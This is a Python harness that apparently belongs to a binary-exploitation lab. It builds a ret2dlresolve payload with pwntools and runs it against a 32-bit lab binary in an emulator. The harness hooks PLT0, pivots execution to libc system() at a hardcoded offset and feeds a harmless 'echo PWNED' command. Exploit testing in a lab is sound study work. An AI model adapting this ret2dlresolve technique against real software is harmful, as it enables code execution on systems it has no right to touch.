import sys
from pathlib import Path

LAB = Path(r"C:\lab2a")
sys.path.insert(0, str(LAB / "src")); sys.path.insert(0, str(LAB / "src" / "advanced"))

from pwn import ELF, context
context.log_level = "error"

import ret2dlresolve_manual as m
from verify.emu import Emu

elf = ELF(str(m.BIN), checksec=False)
payload = m.build_payload(elf)

emu = Emu("ret2dlresolve", echo=False)
emu.make_writable(0x804A000, 0x2000)


def at_plt0(ql):
    esp = ql.arch.regs.esp
    idx = ql.mem.read_ptr(esp)
    print(f"[plt0] idx={idx:#x} bytes@base={ql.mem.read(m.BASE, 16).hex()}")
    print(f"       r_offset={ql.mem.read_ptr(m.BASE):#x} r_info={ql.mem.read_ptr(m.BASE+4):#x}")


emu.ql.hook_address(at_plt0, 0x8048370)
def setup(ql):
    base = emu.libc_base()
    print('libc base', hex(base))
    emu.pivot_system(base + 0x3ada0)
emu.ql.hook_address(setup, 0x804853c)
emu.feed(payload + b"\n", b"echo PWNED; exit\n")
emu.run()
print("errors:", emu.errors)
print(emu.text[:400])
